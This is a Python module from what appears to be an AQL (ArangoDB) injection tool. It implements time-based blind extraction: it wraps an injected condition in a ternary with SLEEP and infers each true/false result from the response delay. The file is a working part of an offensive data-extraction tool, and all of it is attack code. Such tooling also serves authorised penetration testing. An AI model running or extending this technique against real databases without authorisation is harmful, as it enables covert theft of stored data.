"""Time-based blind extraction using response delay measurement."""

import logging
from typing import Optional

from .blind import BlindBasedExtraction

logger = logging.getLogger(__name__)


class TimeBasedExtraction(BlindBasedExtraction):
    """Time-based blind extraction measuring response delay.
    
    Instead of matching response content for True/False, this technique
    measures how long the request takes. If the condition is true,
    the server sleeps for a specified duration before responding.
    
    The tool then treats the boolean result as True if the response
    took longer than expected, False otherwise.
    """
    
    def __init__(
        self,
        delay: float = 1.0,
        injection_engine=None,
    ):
        """Initialize time-based extraction with delay threshold.
        
        Args:
            delay: Delay in seconds to sleep if condition is true (default: 1.0)
                   Supports decimals like 0.5 (500ms) or 1.5 (1500ms)
            injection_engine: Reference to InjectionEngine for making requests
        """
        # Initialize parent but don't use string matching for this technique
        super().__init__(
            string_true=None,
            string_false=None,
            injection_engine=injection_engine
        )
        self.delay = delay
    
    def wrap_payload(self, payload: str) -> str:
        """Wrap payload with ternary operator for time-based detection.
        
        Uses: `({payload} ? FAIL(SLEEP(delay)) : 0)`
        - If payload evaluates to true, SLEEP(delay) executes, delaying response
        - If payload evaluates to false, 0 is returned, no delay
        
        Args:
            payload: AQL payload to inject
            
        Returns:
            str: Payload wrapped with ternary operator for sleep injection
        """
        return f"({payload} ? FAIL(SLEEP({self.delay})) : 0)"
       
    def evaluate_boolean_expression(self, response: str) -> Optional[bool]:
        """Evaluate if response indicates true or false based on timing.
        
        Overrides parent's string-matching logic with timing-based logic.
        
        Args:
            response: Elapsed time in seconds
            
        Returns:
            Optional[bool]: True if response was delayed, False if not, None if error
        """
        elapsed_time =  float(response)
        
        if elapsed_time >= self.delay:
            if self.injection_engine and self.injection_engine.verbose:
                logger.debug(f"Delayed response ({elapsed_time:.2f}s > {self.delay:.2f}s): True")
            return True
        else:
            if self.injection_engine and self.injection_engine.verbose:
                logger.debug(f"Response not delayed ({elapsed_time:.2f}s < {self.delay:.2f}s): False")
            return False
